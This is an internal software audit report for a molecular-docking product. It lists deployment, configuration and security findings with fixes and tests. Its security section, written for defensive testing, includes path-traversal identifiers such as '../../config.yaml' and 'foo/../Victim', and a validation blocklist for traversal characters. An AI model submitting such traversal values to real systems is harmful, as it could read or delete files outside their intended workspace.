| P10-02 `[FIXED v2026-07-07]` | Critical | Both | Reliability & ops / Security | `resolve_compose_file()`'s default branch (`scripts/resolve-compose-file.py:19,55-64`) returns `"docker-compose.yml"` **without checking it exists** (unlike the GPU/CUSTOMER branches, which do `.is_file()` checks). `env_prebuilt_enabled()` (lines 48-52) does an exact, case-sensitive `startswith("DOCKING_PRO_USE_PREBUILT=true")` match. Customer release bundles never ship `docker-compose.yml` or `Dockerfile` (`update-customer.sh:84-94` copy list omits them). Any deviation in a customer-edited `.env` (quotes, `True`, extra space around `=`, as literally instructed in `CUSTOMER_INSTALL.md:74-79,93-95` for GPU/offline setup) silently falls through to a compose file that doesn't exist in the customer's folder, producing a confusing raw docker error instead of actionable guidance. | Make the default branch validate `(root / DEFAULT).is_file()` and raise/print a clear error naming the expected `.env` key/value if no valid compose target is found, instead of returning a possibly-nonexistent default. | scripts/resolve-compose-file.py:19,44-64; scripts/update-customer.sh:84-94 | Yes — test with a malformed `.env` value (e.g. `DOCKING_PRO_USE_PREBUILT=True`, quoted, or extra whitespace) in a customer-only directory (no docker-compose.yml present) and assert a clear error rather than a silently wrong/missing file name. |
| P10-03 `[FIXED v2026-07-07]` | High | Customer | Reliability & ops (dev/customer parity) | `docker-compose.customer.yml` sets `MPLCONFIGDIR=/tmp/matplotlib` only on `docking-pro-api` (line 44), **not** on the main `docking-pro` UI service (env block lines 15-20). This is inverted vs. `docker-compose.yml`/`docker-compose.gpu.yml`, which set it on the main `docking-pro` service (line 23 / line 21) and not on `-api`. Both services run as an arbitrary non-root UID with no `HOME`/passwd entry (`user: "${DOCKING_PRO_UID}:${DOCKING_PRO_GID}"`), so the plot-heavy customer-facing UI loses its writable matplotlib cache dir override that the Dockerfile explicitly provisions (`/tmp/matplotlib`, chmod'd `a+rwx` in Dockerfile:95-101). | Move `MPLCONFIGDIR=/tmp/matplotlib` onto the `docking-pro` service block in `docker-compose.customer.yml` (matching dev/gpu), in addition to or instead of the api service. | docker-compose.customer.yml:15-20 vs 44; docker-compose.yml:23; Dockerfile:95-101 | Yes — an env-parity test asserting `MPLCONFIGDIR` is present under the same service(s) in customer.yml as in docker-compose.yml. |
| P10-04 `[FIXED v2026-07-07]` | High | Customer | Customer release blockers / Docs | `start.bat` has no `--gpu` argument parsing at all (arg loop only handles `--desktop`, lines 5-13) and its compose-file selection short-circuits to `docker-compose.customer.yml` via a plain `findstr` check (lines 35-40) whenever `.env` has `DOCKING_PRO_USE_PREBUILT=true`, **bypassing** `scripts/resolve-compose-file.py`'s GPU logic entirely (it only calls the Python resolver if that findstr doesn't match, line 41-44). `CUSTOMER_INSTALL.md`'s "GPU edition" section (lines 67-82) only documents `./start.sh --gpu` — no Windows equivalent. Windows customers with the marketed GPU edition have no working launch path via `start.bat`. | Add `--gpu` flag parsing to `start.bat` mirroring `start.sh`, route through `resolve-compose-file.py --gpu` consistently (don't special-case the findstr check ahead of it), and document a Windows GPU command in `CUSTOMER_INSTALL.md`. | start.bat:5-13,35-44; CUSTOMER_INSTALL.md:67-82 | Yes — a batch-script smoke test (or a Python test invoking the same resolver logic start.bat is supposed to funnel through) confirming GPU selection works when `.env` has both `DOCKING_PRO_USE_PREBUILT=true` and `DOCKING_PRO_GPU=1`. |
| P10-05 `[FIXED v2026-07-07]` | High | Customer | Reliability & ops | The `docking-pro` (main UI) service in `docker-compose.customer.yml` has **no `healthcheck:` block** at all (lines 4-20), whereas the same service in `docker-compose.yml` (lines 27-32) and `docker-compose.gpu.yml` (lines 32-37) does. Only `docking-pro-api` retains a healthcheck in the customer file (lines 51-56). Customer-side `docker inspect`/`docker ps` health status and support diagnosability for the primary service are degraded vs. dev. | Add the same `healthcheck:` block used in `docker-compose.yml`'s `docking-pro` service to `docker-compose.customer.yml`'s `docking-pro` service. | docker-compose.customer.yml:4-20; docker-compose.yml:27-32 | Yes — extend `tests/test_customer_deploy_boot.py::test_customer_compose_declares_api_profile`-style check to also assert a `healthcheck:` key exists under the `docking-pro` service. |
| P10-06 `[FIXED v2026-07-09 — Batch 25]` | Medium | Both | Science-critical drift | `requirements.txt` (non-Docker/local installs) is **missing `prody>=2.4.0`**, which is present only in `requirements-docker.txt:20` and required by `tests/test_docker_deps.py:11` (`test_prody_importable`). Confirmed empirically: running the tagged tests against the repo's local `.venv` fails with `ModuleNotFoundError: No module named 'prody'`. Anyone doing local (non-Docker) development or a customer's non-Docker script relying on `requirements.txt` will diverge from the Docker-tested environment. | Add `prody>=2.4.0` to `requirements.txt` (or explicitly document that `prody` is a Docker-only/optional dependency and gate `test_docker_deps.py` accordingly). | requirements.txt (missing); requirements-docker.txt:20; tests/test_docker_deps.py:11 | Already exists (`test_docker_deps.py`) but should also run against a `pip install -r requirements.txt` environment in CI, not just Docker. |
| P10-07 `[FIXED v2026-07-09 — Batch 26]` | Medium | Vendor | Reliability & ops | `requirements.txt:23` lists `plip` for plain `pip install`, but `requirements-docker.txt` deliberately drops it (comment line 47: "PLIP is installed separately in the Dockerfile ... after openbabel-wheel") and the Dockerfile installs it with `pip install plip --no-build-isolation` after `openbabel-wheel` (Dockerfile:36-38). A literal `pip install -r requirements.txt` outside Docker installs `plip` in the normal dependency-resolution order, which is exactly the failure mode the Docker file's ordering/`--no-build-isolation` was designed to avoid. | Either remove `plip` from `requirements.txt` with a note pointing to Docker-only installation, or document the required install order (`openbabel-wheel` first, then `plip --no-build-isolation`) for local installs. | requirements.txt:22-23; Dockerfile:34-38 | A local-install smoke test (`pip install -r requirements.txt && python -c "import plip"`) run outside Docker in CI. |
| P10-08 [FIXED v2026-07-07 — Tier 2 B9] | Medium | Customer | Reliability & ops | The customer "upgrade" procedure (generated into `RELEASE_NOTES.txt` by `scripts/update-customer.sh:137-152`) is: `docker compose down` → `docker load` → edit `.env` → restart. There is no backup of the customer's current `.env`, no capture of the currently-running image tag for rollback, and no post-start health verification before the upgrade is considered done. If the new image is broken, the customer has already torn down the last-known-good stack with no automated way back. | Have the generated upgrade notes/steps snapshot the current `.env` and image tag before switching, and add a health-check gate (curl `/`_stcore/health`) after `docker compose up` before declaring success, with documented rollback (`docker compose down`, restore `.env`, `docker compose up`). | scripts/update-customer.sh:137-152 | Yes — a script-level test that a rollback path is documented/scripted, not just referenced ("see docs/UPDATES.md"). |
| P10-09 [FIXED v2026-07-07 — Tier 2 B9] | Medium | Customer | Security & compliance | Every invocation of `scripts/update-customer.sh` regenerates a brand-new random `DOCKING_PRO_API_KEY`, `DOCKING_PRO_LICENSE_SECRET`, and derived `DOCKING_PRO_LICENSE_KEY` into the new release's `.env` (lines 57-58, 71-80). The documented "Customer upgrade" steps only tell an *existing* customer to edit `DOCKING_PRO_IMAGE` in their current `.env` (line 148) — but nothing warns against instead copying the new bundle's `.env` wholesale (a natural thing to do when following "load the new tar + use the new folder"), which would silently invalidate the customer's working Pro license/API key. | Add an explicit warning in `RELEASE_NOTES.txt`/`CUSTOMER_INSTALL.md`: "do not overwrite your existing `.env` — only change `DOCKING_PRO_IMAGE`." | scripts/update-customer.sh:57-58,71-80,145-151 | A doc-content test asserting the upgrade notes explicitly warn against replacing `.env` wholesale. |
| P10-10 [FIXED v2026-07-07 — Tier 2 B9] | Medium | Vendor | Docs & support debt | `scripts/verify-release.sh:52` only runs pytest inside Docker if a container is running with the **exact name** `docking-pro` (`docker ps ... grep -qx 'docking-pro'`). That name is only guaranteed by `docker-compose.yml`'s `container_name: docking-pro` (dev compose, line 7). `docker-compose.customer.yml` sets no `container_name` for either service, so a customer-representative stack (`docker compose -f docker-compose.customer.yml up`) will produce a differently-named container and this "release verification" script will silently fall through to running pytest against the **local Python environment** instead — never actually exercising the shipped customer image. | Detect the actual running container name via `docker compose -f <file> ps -q` for whichever compose file is under test, rather than hardcoding `docking-pro`; explicitly run one verification pass against `docker-compose.customer.yml`. | scripts/verify-release.sh:52-64; docker-compose.yml:7; docker-compose.customer.yml (no container_name) | Yes — verify-release.sh should assert it actually tested the customer image (e.g., by checking `DOCKING_PRO_DEPLOY=customer` inside the exec'd container). |
| P10-11 `[FIXED v2026-07-09 — Batch 26]` | Medium | Vendor | Docs & support debt | `scripts/verify-release.sh:66-75` only prints a `warn` ("Skipping desktop smoke — Docker not available") when Docker itself is unavailable. If Docker *is* available but `scripts/verify_desktop_launch.sh` is missing/non-executable, the `if [[ -x ... ]]` simply fails with **no else/warn branch** — a full "release verification" run can report overall success while silently never running the desktop/compose boot smoke test. | Add an `else warn "verify_desktop_launch.sh missing or not executable — smoke test skipped"` branch. | scripts/verify-release.sh:66-75 | A test invoking verify-release.sh with the smoke script temporarily unexecutable/missing and asserting a warning is emitted. |
| P10-12 [FIXED v2026-07-07 — Section A Batch 2] | High | Customer | Docs & support debt | `CUSTOMER_INSTALL.md:14` tells Linux/WSL customers without Docker to run `sudo bash scripts/install-docker-wsl.sh`, and line 126 references `scripts/link-desktop-to-wsl.ps1` for a Windows security-warning workaround. Neither file is included in `scripts/update-customer.sh`'s release-bundle copy list (lines 84-94: only `resolve-compose-file.py`, `generate-customer-license.sh`, `compose-file.sh`, `verify-release.sh`, `unblock-desktop-exe.ps1`, `verify-release-offline.sh` are copied). A customer following these documented steps from their shipped bundle will find the referenced script missing — a hard blocker for exactly the audience (Docker-less Linux/WSL) these instructions target. | Add `install-docker-wsl.sh` (and `link-desktop-to-wsl.ps1` if still customer-relevant) to the `cp` list in `update-customer.sh`, or remove/rewrite the references in `CUSTOMER_INSTALL.md` if they're dev-only. | CUSTOMER_INSTALL.md:14,126; scripts/update-customer.sh:84-94 | Yes — a release-bundle-content test asserting every script path referenced in `CUSTOMER_INSTALL.md` exists in the assembled `${RELEASE_DIR}`. |

## Risks / Opinions (not confirmed defects)

| ID | Severity | Audience | Area | Finding | Fix (1–2 sentences) | Files | Test to add? |
|---|---|---|---|---|---|---|---|
| P10-13 `[WONTFIX — legacy archive out of scope]` | Low | Vendor | Science-critical drift | `legacy/warfarin_hub/requirements.txt:22` pins `rdkit==2026.3.1` exactly, which directly conflicts with the active project's `rdkit>=2024.3.1,<2026` constraint (`requirements.txt:10`). The `legacy/` tree is excluded from the Docker build via `.dockerignore:8`, so there's no current runtime impact, but the stale/conflicting pin is a trap for anyone consolidating requirements later. | Either delete/archive the legacy requirements file outside the active repo, or add a comment noting it's intentionally frozen/incompatible and must not be merged with root requirements. | legacy/warfarin_hub/requirements.txt:22; requirements.txt:10; .dockerignore:8 | Not needed (dead code path), but a lint rule flagging unused/conflicting requirements files would help. |
| P10-14 [FIXED v2026-07-07 — Tier 2 B9] | Low | Vendor | Docs & support debt | `tests/test_customer_deploy_boot.py:45-49` (`test_customer_compose_declares_api_profile`) only asserts the literal substring `profiles: ["api"]` appears somewhere in `docker-compose.customer.yml`. It doesn't validate the file parses via `docker compose config`, and wouldn't catch structural regressions like P10-03 or P10-05 (missing env var / missing healthcheck on the wrong service). | Strengthen the test to load/parse the compose file (e.g. via `docker compose config` or a YAML diff against docker-compose.yml's structure) rather than a raw substring check. | tests/test_customer_deploy_boot.py:45-49 | Yes — this is itself the "test to add" (parity assertions for healthcheck/env keys across compose files). |
| P10-15 `[ALREADY OK — verified 2026-07-09]` | Low | Both | Security & compliance (intentional?) | `docker-compose.customer.yml:40` hardcodes `DOCKING_PRO_API_BIND=127.0.0.1` (no override), while dev/gpu compose allow `${DOCKING_PRO_API_BIND:-127.0.0.1}`. This looks like an intentional security hardening default, but it also removes customer flexibility to bind the API for LAN/multi-workstation lab use, and this restriction isn't called out anywhere in `CUSTOMER_INSTALL.md`. | If intentional, document it explicitly in `CUSTOMER_INSTALL.md`'s Pro-tier section so customers aren't surprised the API isn't reachable off-host; if not intentional, restore the override pattern. | docker-compose.customer.yml:40; docker-compose.yml:54 | N/A — documentation change, confirm intent with product owner (see Open Questions). |

---

## Dev vs Customer Divergence Sub-table

| Aspect | docker-compose.yml (dev) | docker-compose.customer.yml | Intentional? |
|---|---|---|---|
| `build:` section | Present (`Dockerfile`, context `.`) | Absent (image-only) | Yes — documented in file header comment |
| `container_name` | `docking-pro` / `docking-pro-api` | Not set | Likely fine, but breaks tooling hardcoding `docking-pro` (P10-10) |
| Source/test/script bind-mounts | `./src`, `./tests`, `./scripts` mounted | None mounted | Yes — customer runs baked image |
| `MPLCONFIGDIR` | Set on `docking-pro` (main UI) | Set on `docking-pro` (main UI) | Yes — parity restored (P10-03 FIXED) |
| `PYTEST_CACHE_DIR` | Set on `docking-pro` | Not set | Fine — dev-only test tooling |
| `healthcheck` on `docking-pro` | Present | Present | Yes — parity restored (P10-05 FIXED) |
| `DOCKING_PRO_DEPLOY` env | Not set | `customer` | Yes — used by licensing enforcement |
| `DOCKING_PRO_API_BIND` | Overridable | Hardcoded `127.0.0.1` | Probably intentional hardening, undocumented (P10-15) |
| `DOCKING_PRO_API_REQUIRE_KEY` default | Empty (opt-in) | `1` (opt-out) | Yes — secure-by-default for customers |
| `deploy.resources.limits.memory` | Not set (either service) | `4G` on `docking-pro-api` only | Partial — main UI service has no memory cap either way |
| GPU flag reachable via launcher | `start.sh --gpu` works | `start.bat --gpu` works (via shared resolver) | Yes — Windows parity restored (P10-04 FIXED) |
| Requires `docker load` before first start | N/A (builds from source) | Yes — documented in Step 2 + launcher hints | Yes — gap closed (P10-01 FIXED) |

---

## Phase 10 Top Must-Fix (max 5) — all FIXED (re-verified 2026-07-07)

1. **P10-01 (Critical)** — FIXED: Step 2 documents `docker load`; `start.sh`/`start.bat` print actionable guidance when the customer image is missing.
2. **P10-02 (Critical)** — FIXED: `resolve-compose-file.py` validates targets and tolerates `.env` formatting; `start.bat` surfaces resolver errors instead of falling back to a missing default compose file.
3. **P10-03 (High)** — FIXED: `MPLCONFIGDIR` on `docking-pro` in `docker-compose.customer.yml`.
4. **P10-04 (High)** — FIXED: `start.bat --gpu` + Windows docs; shared resolver for GPU selection.
5. **P10-05 (High)** — FIXED: `healthcheck` on customer `docking-pro` service.

## Open Questions

- Does `scripts/publish-image.sh` (out of scope for this phase) push to a private registry as an alternative to the tar workflow? If so, does that path have its own `docker login`/pull instructions that would close the P10-01 gap for registry-based customers?
- Does the Tauri desktop binary (`desktop/src-tauri/src/lib.rs`, out of scope) auto-detect and `docker load` a bundled tar on first launch? If yes, P10-01 may only affect the browser-mode (`start.sh`/`start.bat`) path, not the "Recommended: Desktop app" path — please confirm before prioritizing the fix.
- Does `docs/UPDATES.md` (out of scope, referenced by `RELEASE_NOTES.txt` and `CUSTOMER_INSTALL.md`) actually contain a rollback procedure? P10-08 assumes it may be thin/absent — worth a dedicated docs-audit pass.
- Is the `DOCKING_PRO_API_BIND` hardcode in `docker-compose.customer.yml` (P10-15) an intentional security decision, or an oversight versus the dev file's override pattern?
- Was `MPLCONFIGDIR` moved to `docking-pro-api` in `docker-compose.customer.yml` deliberately (e.g., because a past incident involved the API service's font cache) or is it simply a copy-paste error from restructuring the file? This materially changes whether P10-03 is a one-line fix or needs a "why" investigation first.
- Confirm whether `verify-release.sh` is ever actually run against `docker-compose.customer.yml` in CI/release process today (P10-10) — if not, this phase suggests the customer image path has effectively zero automated boot verification.

## Phase 11 Audit — Security, Compliance & Multi-Workspace Isolation

| ID | Severity | Audience | Area | Finding | Fix (1–2 sentences) | Files | Test to add? |
|---|---|---|---|---|---|---|---|
| P11-001 [ALREADY OK — verified 2026-07-07] | Critical | Both | Path traversal | **[Confirmed]** `delete_station`, `load_station_meta`, `save_station_meta`, `load_station_config`, and `save_station_config` call `station_root(station_id)` without `validate_station_id()`. A `station_id` like `foo/../OtherStation` resolves outside the intended directory; `delete_station` can remove another station or sibling paths under `workspaces/`. Only `station_exists` validates (manager.py:192–195). | Call `validate_station_id()` at the top of every public manager entry point that accepts `station_id`, and reject resolved paths that escape `workspaces/`. | `manager.py:142–187`, `paths.py:53–55` (via import) | Yes — `delete_station("foo/../Victim")` must not remove `Victim`; same for load/save. |
| P11-002 `[ALREADY OK — verified 2026-07-07]` | High | Both | Workspace isolation | **[Confirmed]** `load_demo_project(station_id, …)` writes config via `save_master_config(…, station_id)` but copies sample results via `rel("results", *rel_parts)` (demo_loader.py:43), which uses the **active** station (`paths.rel`), not the `station_id` argument. If active station ≠ target station, demo artifacts land in the wrong workspace or in project-root `results/` when no station is active. | Build destination paths with `station_root(station_id) / "results" / …` after validating `station_id`; do not rely on `rel()`. | `demo_loader.py:37–45` | Yes — call `load_demo_project("A")` with active station `"B"`; assert files only under `workspaces/A/`. |
| P11-003 `[ALREADY OK — verified 2026-07-07]` | High | Customer | Multi-tenant data leak | **[Confirmed]** `list_team_runs()` without `user_id` returns all rows from the shared DB (workspace_db.py:86–88). Enterprise team index is a single `workspaces/_team.db` with no `station_id` filter on reads. Any caller omitting `user_id` exposes every user’s runs. | Require `user_id` (or `station_id`) on list queries; default-deny when unset. Add optional admin-only unscoped listing behind explicit auth. | `workspace_db.py:14–15`, `76–89` | Yes — insert runs for two users; unscoped `list_team_runs()` must not return both. |
| P11-004 `[ALREADY OK — verified 2026-07-07]` | High | Customer | Compliance / tamper evidence | **[Confirmed]** Audit trail is not append-only or tamper-evident: `write_audit_trail` overwrites `run_dir/audit.json` in place (audit_trail.py:73–74). No hash chain, signature, or immutability controls. PDF export is described as “signed-style” but is unsigned (audit_trail.py:103–104, 166–170). | Use append-only JSONL or WORM storage plus HMAC/signatures with a server-held key; verify on certificate export. | `audit_trail.py:71–75`, `103–172` | Yes — rewrite `audit.json` after run; export must detect tampering. |
| P11-005 `[ALREADY OK — verified 2026-07-07]` | Medium | Both | Path traversal | **[Risk]** `load_audit_trail(run_id)` builds paths via `rel("runs", run_id, "audit.json")` with no validation on `run_id` (audit_trail.py:78–79). A `run_id` containing `..` can read files outside `runs/` within the active workspace (or project root if no station is active). | Restrict `run_id` to `^[A-Za-z0-9_\-]+$` (or similar) before path join; resolve and assert path stays under the runs directory. | `audit_trail.py:78–82`, `85–108` | Yes — `load_audit_trail("../../config.yaml")` must raise or return `None`. |
| P11-006 `[FIXED v2026-07-07]` | Medium | Customer | Compliance attribution | **[Confirmed]** Audit `user` comes from spoofable `DOCKING_PRO_USER` env defaulting to `"local"` (audit_trail.py:47). No authenticated identity binding in the audit record. | Populate `user` from authenticated session/API identity; treat env var as display fallback only in dev. | `audit_trail.py:47`, `.env.example:7–8` | Yes — assert audit record uses authenticated user when auth context exists. |
| P11-007 `[FIXED v2026-07-09 — Batch 26]` | Medium | Customer | Audit coverage gaps | **[Risk]** Audit captures input hashes at run end only; no `station_id`, software version, output/result hashes, config-change events, or station create/delete actions. `write_audit_trail` vs `load_audit_trail` use different path strategies (explicit `run_dir` vs `rel()`), so records can be missed if active station differs. | Extend schema with `station_id`, version, output hashes; add event logging for config/station mutations; align load path with write location. | `audit_trail.py:44–68`, `71–79` | Yes — audit written under station A must load when station A is active. |
| P11-008 `[ALREADY OK — verified 2026-07-09]` | Medium | Both | Workspace isolation | **[Risk]** `is_demo_station` and `demo_loader` join `workspaces / station_id` without validation (demo_loader.py:53). Same traversal class as P11-001 for read paths. Weak heuristic: any project name containing `"demo"` (demo_loader.py:58). | Validate `station_id` before path use; use explicit metadata flag (e.g. `station.yaml: demo: true`) instead of name substring. | `demo_loader.py:51–58` | Yes — traversal `station_id` rejected; renamed non-demo project not flagged as demo. |
| P11-009 `[FIXED v2026-07-09 — Batch 26]` | Medium | Both | Temp file / shared cache | **[Risk]** Compose sets predictable shared `/tmp` paths: `MPLCONFIGDIR=/tmp/matplotlib` (docker-compose.yml:23, docker-compose.customer.yml:44) and dev-only `PYTEST_CACHE_DIR=/tmp/.pytest_cache` (docker-compose.yml:24). Multiple concurrent sessions in one container share writable `/tmp` subtrees — cache collision or cross-session file visibility. | Set per-user/per-session temp dirs (`/tmp/docking-pro-$UID-$SESSION`) or use `tempfile.mkdtemp` in app code. | `docker-compose.yml:23–24`, `docker-compose.customer.yml:44` | Optional — concurrent sessions use distinct MPLCONFIGDIR paths. |
| P11-010 `[FIXED v2026-07-09 — Batch 26]` | Medium | Both | Ops / isolation architecture | **[Risk]** Compose mounts global `./runs` and `./results` alongside per-station trees under `./workspaces` (docker-compose.yml:17–18, docker-compose.customer.yml:11–12). Code using `rel()` without an active station falls back to project-root paths (`paths.rel:66–71`), enabling cross-workspace data mixing if callers forget to set active station. | Document/enforce station-scoped I/O; deprecate root-level `runs/`/`results/` mounts for multi-workspace deployments. | `docker-compose.yml:11–19`, `docker-compose.customer.yml:9–14` | No (architecture/docs). |
| P11-011 [ALREADY OK — verified 2026-07-07 — Batch 22 P3-019] | Medium | Vendor | Reliability / concurrency | **[Risk]** `test_run_lock.py` shows a single project-level lock (`.active_pipeline.lock` via `run_lock` import): one active pipeline blocks all stations on the deployment. Not per-workspace isolation for concurrent runs. | Scope locks per `station_id` (e.g. `workspaces/{id}/.active_pipeline.lock`) or document single-run limitation. | `tests/test_run_lock.py:16–34` | Yes — locks for station A and B should not block each other. |
| P11-012 `[ALREADY OK — verified 2026-07-09]` | Low | Vendor | SQL injection | **[Confirmed negative]** `workspace_db.py` uses parameterized `?` placeholders throughout (lines 56–64, 81–88); no string-formatted SQL found in tagged DB code. | No change required; keep parameterized queries for any new queries. | `workspace_db.py:56–88` | No |
| P11-013 `[ALREADY OK — verified 2026-07-09]` | Low | Vendor | Insecure defaults / secrets | **[Confirmed negative]** `.env.example` contains placeholders only (`change-me`, commented secrets); no committed credentials. Customer compose defaults `DOCKING_PRO_API_REQUIRE_KEY=1` (docker-compose.customer.yml:42) and binds ports to `127.0.0.1` (lines 8, 29). Dev compose defaults tier `academic` and empty API key — acceptable for local dev. | Ship customer docs requiring `.env` with strong secrets; keep dev vs customer compose separation. | `.env.example:1–41`, `docker-compose.yml:25–56`, `docker-compose.customer.yml:38–42` | No |
| P11-014 [FIXED v2026-07-07 — Tier 2 B12] | Low | Vendor | Test gaps | **[Risk]** Traversal validation is tested only on `validate_station_id` (test_workspace_manager.py:65–67), not on `delete_station`/`load_*`. Audit tests cover PDF export only (test_audit_trail.py:11–27), not integrity or isolation. No tests for `demo_loader` station targeting or `workspace_db` scoping. | Add regression tests for P11-001, P11-002, P11-003, P11-004. | `tests/test_workspace_manager.py`, `tests/test_audit_trail.py` | — (meta) |
| P11-015 `[ALREADY OK — verified 2026-07-09]` | Low | Customer | Ops | **[Risk]** Customer compose omits healthchecks on the Streamlit `docking-pro` service (docker-compose.customer.yml:4–20) while API has one (lines 51–56). Silent UI failures harder to detect in production. | Mirror dev healthcheck on customer UI service. | `docker-compose.customer.yml:4–20` vs `docker-compose.yml:27–32` | No |

---

### Phase 11 Top Must-Fix

1. **P11-001** — Enforce `validate_station_id()` on all manager CRUD/delete paths before any filesystem access.
2. **P11-002** — Fix `demo_loader` to copy sample data into `station_root(station_id)`, not `rel()` / active-station paths.
3. **P11-003** — Make `list_team_runs` user- or station-scoped by default; never return all users’ runs without admin authorization.
4. **P11-004** — Add tamper-evident audit storage (append-only log + signature/HMAC); stop advertising PDF as “signed-style” without crypto.
5. **P11-005** — Validate/sanitize `run_id` in `load_audit_trail` and certificate export functions.

### Phase 11 re-audit (2026-07-07): P11-002 through P11-006

- **P11-002** `[ALREADY OK — verified 2026-07-07]` — `demo_loader.py::load_demo_project` (current lines 25–52) validates `station_id` via `validate_station_id()` first, then builds `results_root = station_root(safe_id) / "results"` (line 43) and joins every copied file under it — it no longer calls `rel()` at all. Regression test `tests/test_workspace_manager.py::test_load_demo_project_uses_target_station_not_active_station` creates two stations, sets the *other* one active, loads the demo into the *target* station, and asserts the sample file lands only under `workspaces/<target>/results/…` and not under the active station's or project-root `results/`. `test_load_demo_project_rejects_traversal_and_cannot_escape_workspaces` additionally covers traversal rejection. Both pass (`pytest tests/test_workspace_manager.py -q` → 25 passed with the venv's rdkit available).
- **P11-003** `[ALREADY OK — verified 2026-07-07]` — `workspace_db.py::list_team_runs` (current lines 77–111) raises `ValueError("user_id or station_id is required")` when called with neither `user_id` nor `station_id` — unscoped reads are rejected outright, not merely discouraged. Regression test `tests/test_workspace_manager.py::test_list_team_runs_requires_scope` inserts runs for two different users/stations, asserts the unscoped call raises, and asserts `user_id="alice"` / `station_id="StationB"` scoped calls each return only their own row. Passes.
- **P11-004** `[ALREADY OK — verified 2026-07-07]` — `audit_trail.py::write_audit_trail` (current lines 126–139) appends a `{"record": …, "hmac": …}` envelope as one line to `run_dir/audit.jsonl` (`open(out, "a", …)`), never overwriting prior entries; the HMAC is computed via `_sign_record()`/`hashlib.sha256`+`hmac.new` over the canonical-JSON record, and `_load_signed_envelope()`/`_verify_record()` re-verify it with `hmac.compare_digest` on every read, raising `AuditIntegrityError` on any mismatch. PDF export (`export_audit_certificate_pdf_bytes`) calls `load_audit_trail_verified()`, which raises/propagates `AuditIntegrityError` for a tampered log, so a tampered record can no longer produce a certificate. Regression tests `tests/test_audit_trail.py::test_write_audit_trail_appends_jsonl_without_overwriting` (two writes → 2 JSONL lines, file grows, latest record wins) and `test_tampered_audit_log_is_rejected` (hand-edit the JSON payload post-write → `load_audit_trail` returns `None`, `load_audit_trail_verified` raises `AuditIntegrityError`, PDF export returns `b""`) both pass.
- **P11-005** `[ALREADY OK — verified 2026-07-07]` — `audit_trail.py::validate_run_id` (current lines 49–65) rejects empty/whitespace-only ids, any id containing `..`, `/`, `\`, or NUL, anything failing `^[A-Za-z0-9_\-]+$`, and additionally resolves the candidate path and asserts (`Path.relative_to`) it stays under the resolved `runs/` root before returning — a `run_id` like `foo/../OtherRun` is caught by the character blocklist even before the resolve step. `load_audit_trail()` and `_audit_jsonl_path()` both route through `validate_run_id()` and fail closed (`return None` / propagate `ValueError`) on invalid input. Regression test `tests/test_audit_trail.py::test_load_audit_trail_rejects_traversal` is parametrized over `../../config.yaml`, `foo/../OtherRun`, `..`, `run/id`, `run\id`, `""`, and `"   "`, asserting both `validate_run_id` raises and `load_audit_trail` returns `None` for each. Passes.
- **P11-006** `[FIXED v2026-07-07]` — `audit_trail.py::build_audit_record`/`write_audit_trail` previously populated the record's `user` field solely from `os.environ.get("DOCKING_PRO_USER", "local")` — spoofable by anyone with process-env access, with no way for an authenticated caller to bind a real identity. Added an optional `authenticated_user: str | None = None` keyword parameter to both functions, resolved via a new `_resolve_audit_user()` helper: when a non-empty `authenticated_user` is supplied (intended to be populated by callers from a verified API key / authenticated session — e.g. the REST API's already-validated `X-API-Key` or a UI session identity) it always wins and the record gets `"user_source": "authenticated"`; otherwise the record falls back to the env var with `"user_source": "env_fallback"`, and both certificate exporters (`export_audit_certificate_bytes`, `export_audit_certificate_pdf_bytes`) now render `"(unauthenticated - env fallback)"` next to the user name whenever `user_source != "authenticated"`, so a reviewer can no longer mistake an unauthenticated dev-env value for a verified identity. Wiring an actual authenticated identity through the REST API (`server.py`) and orchestrator (`orchestrator.py`) call sites into this new parameter is a separate, larger change spanning files outside this pass's scope and was intentionally left as follow-up — this fix makes the audit-trail module itself capable of recording and clearly labeling a real identity the moment a caller supplies one, without silently misrepresenting today's env-only callers as authenticated. Added regression tests in `tests/test_audit_trail.py`: `test_audit_record_uses_authenticated_identity_over_env_var` (authenticated value wins over a spoofed env var), `test_audit_record_falls_back_to_env_var_when_unauthenticated`, `test_audit_record_defaults_to_local_when_no_identity_available`, `test_write_audit_trail_persists_authenticated_user` (end-to-end through the JSONL/HMAC path and text certificate export), and `test_export_audit_certificate_flags_unauthenticated_env_fallback_user`. **Verification:** `pytest tests/test_audit_trail.py tests/test_workspace_manager.py -q` → 33 passed. `pytest tests/ -q` → 577 passed, 8 skipped, 1 pre-existing unrelated failure (`test_cloud_job_submitter.py::test_slurm_script_escapes_project_name_command_injection` — a Slurm shell-injection test with no reference to `audit_trail`/`demo_loader`/`workspace_db`, confirmed out of scope for this pass and not touched).

---

### Open Questions

1. Where are pipeline run directories authoritative — per-station `workspaces/{id}/runs/` or global `./runs/`? Write vs load path logic in `audit_trail.py` depends on this.
2. Is unscoped `list_team_runs()` intentional for a shared “team dashboard,” or should Enterprise deployments always filter by authenticated user?
3. What GLP / 21 CFR Part 11 requirements apply — is unsigned SHA-256 of inputs sufficient, or are electronic signatures and audit immutability mandatory for your customers?
4. Should customer deployments block creation of demo stations (`load_demo_project`) or segregate demo data in a non-production namespace?
5. Is single global pipeline lock (`test_run_lock.py`) an accepted product constraint for multi-station servers, or a bug?
6. Will multiple Streamlit/API replicas share one `./workspaces` volume (NFS/K8s)? If yes, SQLite `_team.db` and file locks need a concurrency strategy not visible in tagged files.

# Phase 12 — Test Coverage & CI Meta-Audit

## 1. Source inventory (`src/docking_pro/`, 96 `.py` files)

| Package | Modules |
|---------|---------|
| **root** | `__init__.py`, `paths.py`, `logging_config.py` |
| **api/** | `__init__.py`, `server.py`, `job_store.py` |
| **batch/** | `__init__.py`, `queue_runner.py` |
| **chemistry/** | `__init__.py`, `ensemble_tools.py`, `enantiomer_tools.py`, `protonation.py`, `reference_ligands.py`, `sascorer.py`, `tautomer_tools.py`, `vs_metrics.py`, `warhead_presets.py`, `sa_score/__init__.py`, `sa_score/ertl_sascorer.py` |
| **cloud/** | `aws_batch.py`, `job_submitter.py` |
| **compliance/** | `audit_trail.py` |
| **db/** | `workspace_db.py` |
| **export/** | `__init__.py`, `methods_export.py`, `pdf_export.py`, `report_export.py` |
| **licensing/** | `__init__.py`, `license_manager.py`, `tier.py`, `tier_manager.py` |
| **pipeline/** | `__init__.py`, `analysis.py`, `cancel.py`, `config_utils.py`, `covalent_engine.py`, `covalent_prep.py`, `docking_engine.py`, `dry_run.py`, `gnina_engine.py`, `grid_box.py`, `ligand_prep.py`, `orchestrator.py`, `pipeline_utils.py`, `pocket_detection.py`, `plip_backfill.py`, `protein_prep.py`, `receptor_paths.py`, `run_defaults.py`, `run_lock.py` |
